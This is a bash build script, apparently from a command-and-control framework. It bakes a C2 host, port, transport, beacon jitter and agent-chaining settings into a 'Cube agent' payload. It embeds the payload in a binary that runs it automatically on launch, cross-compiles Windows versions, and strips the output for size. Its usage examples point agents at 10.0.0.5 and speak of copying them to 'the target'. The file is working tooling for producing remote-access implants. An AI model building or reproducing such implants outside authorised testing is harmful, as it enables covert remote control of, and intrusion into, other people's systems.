#!/usr/bin/env bash
# embed_build.sh - build a self-contained cuber binary with a baked C2 config
# and a pre-loaded bytecode payload (e.g. the Cube agent).
#
# The payload runs when the binary is executed with NO arguments. It is
# stored in a dedicated .bcvm_payload section (BCVM_EMBED_PAYLOAD machinery,
# see docs/embedded_payload.md).
#
# Usage:
#   tools/embed_build.sh --bc agents/cube_agent.cube [options]
#   tools/embed_build.sh --bc agents/cube_agent.bc  [options]
#
# Options (all optional except --bc):
#   --bc FILE          payload: .bc bytecode, or a .cube source that is
#                      compiled first (host-program compile, default bases)
#   --out NAME         output binary path (default: ./cuber-agent[-.exe])
#   --c2-host HOST     bake the C2 host into an agent payload
#   --c2-port PORT     bake the C2 port
#   --c2-transport T   bake the transport: tcp | http | https
#   --c2-poll MS       bake the poll interval (ms, numeric)
#   --c2-jitter MS     bake the extra jitter (ms, numeric)
#   --link-port PORT   bake the link listen port (agent chaining)
#   --link-host HOST   bake the link listen interface (default untouched)
#   --globals-base N   global-slot base used when compiling a .cube payload
#                      (default 0). The Cube agent MUST be built at 128:
#                      server-dispatched job modules live in globals 0-127,
#                      an agent at base 0 registers but never runs a job
#                      (see docs/agent.md).
#   --build-type TYPE  CMake build type (default: Release, which carries the
#                      size flags; -Os, --gc-sections, -s, and with clang +
#                      -DBCVM_SIZEOPT=ON also LTO/lld/icf)
#   --toolchain FILE   CMake toolchain file (e.g. the mingw one for Windows)
#   -D KEY=VALUE       extra CMake defines (repeatable)
#
# The C2 options are baked by rewriting the config.set("C2", ...) defaults in
# a temp copy of the payload source, so they work for any payload using the
# same config keys (the shipped Cube agent does).
#
# Examples:
#   # Linux agent pointing at 10.0.0.5:9020 over HTTP:
#   tools/embed_build.sh --bc agents/cube_agent.cube \
#       --c2-host 10.0.0.5 --c2-port 9020 --c2-transport http --out cuber-agent
#
#   # Windows agent (cross-compile, run under wine or copy to the target):
#   tools/embed_build.sh --bc agents/cube_agent.cube \
#       --c2-host 10.0.0.5 --c2-port 9001 \
#       --toolchain cmake/toolchains/mingw-w64-x86_64.cmake --out cuber-agent.exe
set -euo pipefail

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
BC=""
OUT=""
BUILD_TYPE="Release"
TOOLCHAIN=""
declare -a CMAKE_DEFS=()
C2_HOST="" C2_PORT="" C2_TRAN="" C2_POLL="" C2_JITR="" C2_LINKP="" C2_LINKH=""
GLOBALS_BASE="0"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --bc) BC="$2"; shift 2;;
    --out) OUT="$2"; shift 2;;
    --c2-host) C2_HOST="$2"; shift 2;;
    --c2-port) C2_PORT="$2"; shift 2;;
    --c2-transport) C2_TRAN="$2"; shift 2;;
    --c2-poll) C2_POLL="$2"; shift 2;;
    --c2-jitter) C2_JITR="$2"; shift 2;;
    --link-port) C2_LINKP="$2"; shift 2;;
    --link-host) C2_LINKH="$2"; shift 2;;
    --globals-base) GLOBALS_BASE="$2"; shift 2;;
    --build-type) BUILD_TYPE="$2"; shift 2;;
    --cc) CC_BIN="$2"; shift 2;;
    --toolchain) TOOLCHAIN="$2"; shift 2;;
    -D) CMAKE_DEFS+=("-D$2"); shift 2;;
    -D*) CMAKE_DEFS+=("$1"); shift 1;;
    -h|--help) grep '^#' "$0" | sed 's/^# \{0,2\}//'; exit 0;;
    *) echo "unknown option: $1 (see --help)" >&2; exit 1;;
  esac
done

if [[ -z "$BC" ]]; then
  echo "embed_build.sh: --bc <payload> is required (see --help)" >&2
  exit 1
fi
if [[ ! -f "$BC" ]]; then
  echo "embed_build.sh: payload not found: $BC" >&2
  exit 1
fi

BUILD_DIR="$(mktemp -d "$REPO_ROOT/build-embed-XXXXXX")"
trap 'rm -rf "$BUILD_DIR"' EXIT

# ---- prepare the payload bytecode -------------------------------------
PAYLOAD_BC="$BC"
case "$BC" in
  *.cube|*.mbc1)  # .mbc1 = legacy alias
    SRC="$BUILD_DIR/payload.cube"
    cp "$BC" "$SRC"
    # Bake the C2 profile: each config.set("C2", "<KEY>", ...) line is
    # rewritten (whole-line rewrite, so customized copies work too).
    bake() { # KEY VALUE
      local key="$1" val="$2"
      [[ -z "$val" ]] && return 0
      python3 "$REPO_ROOT/tools/bake_c2.py" "$SRC" "$key" "$val" \
        || { echo "embed_build: failed to bake C2 key $key" >&2; exit 1; }
    }
    bake HOST "$C2_HOST"
    bake PORT "$C2_PORT"
    bake TRAN "$C2_TRAN"
    bake POLL "$C2_POLL"
    bake JITR "$C2_JITR"
    bake LNKP "$C2_LINKP"
    bake LNKH "$C2_LINKH"
    PAYLOAD_BC="$BUILD_DIR/payload.bc"
    python3 "$REPO_ROOT/tools/cube_lang.py" "$SRC" -o "$PAYLOAD_BC" \
      --globals-base "$GLOBALS_BASE"
    echo "[embed_build] compiled payload: $BC (C2 profile baked at build time," \
         "globals-base $GLOBALS_BASE)"
    ;;
  *) echo "[embed_build] using pre-built bytecode: $BC" ;;
esac

# ---- configure + build ------------------------------------------------
# Pick clang when available: with -DBCVM_SIZEOPT=ON it enables LTO + lld +
# identical-code-folding, the biggest single size win on ELF. Override with
# --cc (or an extra -D) if you want another compiler.
CC_BIN="${CC_BIN:-}"
if [[ -z "$CC_BIN" ]]; then
  if command -v clang >/dev/null 2>&1; then
    CC_BIN="$(command -v clang)"
  else
    CC_BIN=""   # CMake default toolchain
  fi
fi

CMAKE_ARGS=(
  -S "$REPO_ROOT" -B "$BUILD_DIR/build"
  -DCMAKE_BUILD_TYPE="$BUILD_TYPE"
  -DBCVM_EMBED_PAYLOAD=ON
  -DBCVM_EMBED_PAYLOAD_PATH="$PAYLOAD_BC"
  -DBCVM_SIZEOPT=ON
)
[[ -n "$TOOLCHAIN" ]] && CMAKE_ARGS+=(-DCMAKE_TOOLCHAIN_FILE="$TOOLCHAIN")
if [[ -n "$TOOLCHAIN" ]]; then
  # cross-build: let the toolchain pick the compiler (do not force clang)
  :
elif [[ -n "$CC_BIN" ]]; then
  CMAKE_ARGS+=(-DCMAKE_C_COMPILER="$CC_BIN")
fi
CMAKE_ARGS+=("${CMAKE_DEFS[@]}")
echo "[embed_build] cmake ${CMAKE_ARGS[*]}"
cmake "${CMAKE_ARGS[@]}" >/dev/null
cmake --build "$BUILD_DIR/build" -j"$(nproc 2>/dev/null || echo 2)" >/dev/null

# ---- ship -------------------------------------------------------------
BIN="$BUILD_DIR/build/cuber"
OUT_EXT=""
if [[ ! -f "$BIN" && -f "$BUILD_DIR/build/cuber.exe" ]]; then
  BIN="$BUILD_DIR/build/cuber.exe"
  OUT_EXT=".exe"
fi
[[ -z "$OUT" ]] && OUT="./cuber-agent${OUT_EXT}"
cp "$BIN" "$OUT"
SIZE="$(stat -c '%s' "$OUT" 2>/dev/null || wc -c < "$OUT")"
echo "[embed_build] built $OUT ($SIZE bytes)"
echo "[embed_build] run it with no arguments - the payload starts itself"
